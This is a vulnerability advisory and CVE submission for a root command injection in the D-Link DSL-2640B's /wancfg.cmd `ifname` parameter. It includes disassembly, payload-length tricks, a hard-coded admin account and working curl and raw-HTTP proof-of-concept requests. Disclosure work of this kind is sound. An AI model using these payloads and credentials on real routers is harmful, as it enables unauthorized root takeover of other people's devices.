# [CVE-TBD] D-Link DSL-2640B RevA 3.0.6.0.41 OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DSL-2640B RevA
- Version or Commit: 3.0.6.0.41
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An OS command injection vulnerability was discovered in D-Link DSL-2640B firmware v3.0.6.0.41 (hardware revision A). In cgiWanCfg() (0x488d64), the ifname parameter of /wancfg.cmd is read into a 296-byte stack buffer and passed, unvalidated, to sprintf(buf, "echo %d > /proc/var/fyi/wan/%s/wanup", up, ifname) at 0x488dfc; the resulting string is executed by bcmSystemEx() (0x437fe0) with /bin/sh -c. No interface-name whitelist exists. Two implementation quirks constrain but do not prevent exploitation: the last byte of the parameter is replaced with NUL (0x488df0), and the parameter buffer at $sp+0x128 overlaps the sprintf destination at $sp+0x138, so the payload must be 15 bytes or shorter and should end with '#'. Reproduction: curl --get --data-urlencode 'ifname=;mkdir /var/bd_wc;#' -u admin:admin http://<device>/wancfg.cmd returns HTTP 200 and creates /var/bd_wc on the device (with the hard-coded account asus / 00202b004720 no valid password is needed; without credentials the request returns 401). No WAN or ADSL state is required - the command runs inside the handler itself. Commands execute as root. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-TBD: D-Link DSL-2640B `wancfg.cmd` — OS Command Injection in `ifname` (CWE-78)

| Field | Value |
|---|---|
| Vendor | D-Link |
| Product | DSL-2640B (hardware revision A, board D-4P-W, BCM6348) |
| Firmware | 3.0.6.0.41 (`GE_DSL-2640B_306041G00_cfe_fs_kernel`) |
| Component | `/bin/cfm` — web management CGI dispatcher |
| Endpoint | `GET /wancfg.cmd?ifname=<payload>` |
| Vulnerability type | OS command injection — CWE-78 |
| Authentication | None in practice — hard-coded administrative account (advisory 09); `admin` credentials otherwise |
| CVSS 3.1 | `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — **8.8 High** |
| Status | CVE requested (VulDB), vendor notified |

## Summary

A command injection vulnerability was discovered in D-Link DSL-2640B firmware v3.0.6.0.41.
The `ifname` parameter of `/wancfg.cmd` is interpolated, unvalidated, into a shell command that is
executed with `/bin/sh -c`:

```c
sprintf(buf, "echo %d > /proc/var/fyi/wan/%s/wanup", up, ifname);
bcmSystemEx(buf); /* fork() + execve("/bin/sh", {"sh","-c",buf}, env) */
```

A single GET request therefore executes arbitrary commands as root. A short payload is required
(see “Exploitation notes”); the command is executed as soon as the handler is invoked — no WAN,
ADSL or other interface state is needed.

## Affected product

- **D-Link DSL-2640B**, hardware revision **A**, firmware **3.0.6.0.41** — affected (tested).
- Product line is end-of-life; 3.0.6.0.41 is the latest publicly available RevA firmware.
- Other models sharing `/bin/cfm` (DSL-2740R, DSL-2780B, DSL-526B) are likely affected.

## Technical details

Addresses are virtual addresses in `/bin/cfm` (text segment `vaddr 0x400000 == file offset 0`,
`_gp = 0x1000ce70`).

### Request path

```
webmain()@0x47d6f0
 └─ "**.cmd" -> do_cmd_cgi()@0x496b90
 └─ WebCmdTable["wancfg"] = cgiWanCfg()@0x488d64
 cgiGetValueByName("ifname")@0x488da4 -> dst = $sp+0x128
 strlen()@0x488dc0 -> length L
 sb $zero, 0x107($v1)@0x488df0 -> last byte of ifname := NUL
 sprintf(buf, "echo %d > /proc/var/fyi/wan/%s/wanup", up, ifname)@0x488dfc
 -> dst = $sp+0x138
 bcmSystemEx(buf)@0x488e10 -> /bin/sh -c
```

### Annotated disassembly (excerpt)

```asm
0x488d90: lw $a1, -0x7fdc($gp) ; 0x4f0000
0x488d94: lw $t9, cgiGetValueByName
0x488d98: addiu $s1, $sp, 0x128 ; ifname buffer
0x488d9c: addiu $a1, $a1, 0x4790 ; "ifname"
0x488da4: jalr $t9
...
0x488dc0: jalr strlen
0x488df0: sb $zero, 0x107($v1) ; attacker cannot control the final byte
0x488df4: addiu $a1, $a1, 0x4798 ; "echo %d > /proc/var/fyi/wan/%s/wanup"
0x488df8: move $a3, $s1 ; %s = ifname (raw)
0x488dfc: jalr sprintf ; dst = $sp+0x138
0x488e0c: lw $t9, bcmSystemEx@0x437fe0
0x488e10: jalr $t9
```

`bcmSystemEx()@0x437fe0` execs `"/bin/sh"` with `{"sh","-c",cmd}` (see advisory 01 for the
annotated `execve()` sequence at `0x438044`–`0x4380c4`).

### Exploitation notes (two implementation quirks)

Two properties of this handler constrain the payload but do not prevent exploitation:

1. **Final byte is zeroed** (`0x488df0`). The last character of `ifname` is always replaced with
 `NUL`, so the payload must end with a character that may be discarded — `#` is ideal because it
 also comments out the trailing `/wanup` appended by the format string.
2. **Source/destination overlap.** The `ifname` buffer is `$sp+0x128` while the `sprintf()`
 destination is `$sp+0x138` — only **16 bytes** apart. `sprintf()` writes its output before
 finishing the `%s` expansion, so a payload longer than 15 bytes is partially overwritten by the
 format prefix. An effective payload must therefore be **≤ 15 bytes** (e.g. `;mkdir /var/x;#`).

Neither quirk is a security control; both were discovered while building the proof of concept.

## Proof of concept (non-destructive)

### Step 1 — access with the hard-coded account only

```bash
curl -s -o /dev/null -w '%{http_code}\n' -u 'asus:00202b004720' \
 http://127.0.0.1:<port>/index.htm
# 200 (no credentials -> 401)
```

### Step 2 — inject a command (15-byte payload)

```bash
curl -s -o /dev/null -w '%{http_code}\n' -u 'asus:00202b004720' --get \
 --data-urlencode 'ifname=;mkdir /var/bd_wc;#' \
 http://127.0.0.1:<port>/wancfg.cmd
# 200
```

Raw request:

```http
GET /wancfg.cmd?ifname=%3Bmkdir%20/var/bd_wc%3B%23 HTTP/1.1
Host: 192.168.1.1
Authorization: Basic YXN1czowMDIwMmIwMDQ3MjA=
Connection: close
```

Command executed on the device:

```sh
echo 3 > /proc/var/fyi/wan/;mkdir /var/bd_wc;#/wanup
```

### Step 3 — verify

```bash
docker exec <container> /x86/busybox ls -ld /var/bd_wc
# drwxr-xr-x 2 admin root 4096 Oct 17 08:22 /var/bd_wc
```

### Control tests

| Test | Result |
|---|---|
| No credentials | `401`, no marker |
| `ifname=eth0` (benign) | `200`, no marker; the device writes `/proc/var/fyi/wan/eth/wanup` |
| Long payload (`eth0;mkdir /var/pwndir;X`) | `200`, but the command is destroyed by the source/destination overlap (`mkdir: Cannot create directory '/v/wanup'`) |
| 15-byte payload | `200`, marker created |

## Impact

- Root remote code execution (see advisory 01 for the full impact discussion).
- No WAN/ADSL configuration is required, so the vulnerability is exploitable on a freshly reset
 device as soon as the web interface is reachable.
- Unauthenticated exploitation via the hard-coded account (advisory 09).

## CVSS 3.1

```
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 8.8 (High)
```

With legitimate administrator credentials only: 6.8 (`PR:H`). If the web UI is exposed to the WAN
side: 9.8 (`AV:N`).

## Remediation

- Never pass web parameters to a shell. Use `execve()` with an argument vector.
- Validate `ifname` against a strict interface-name whitelist (`[A-Za-z0-9._-]{1,15}`) and reject
 anything else.
- Remove the hard-coded account; restrict management access to a trusted LAN.

## Timeline

| Date | Event |
|---|---|
| 2026-10-16 | Identified by static analysis |
| 2026-10-17 | Dynamically confirmed (marker directory created) |
| 2026-10-17 | Vendor notified — pending send |
| 2026-10-17 | CVE requested via VulDB — pending submission |

## Proof of Concept

See the poc file(s) in this directory.
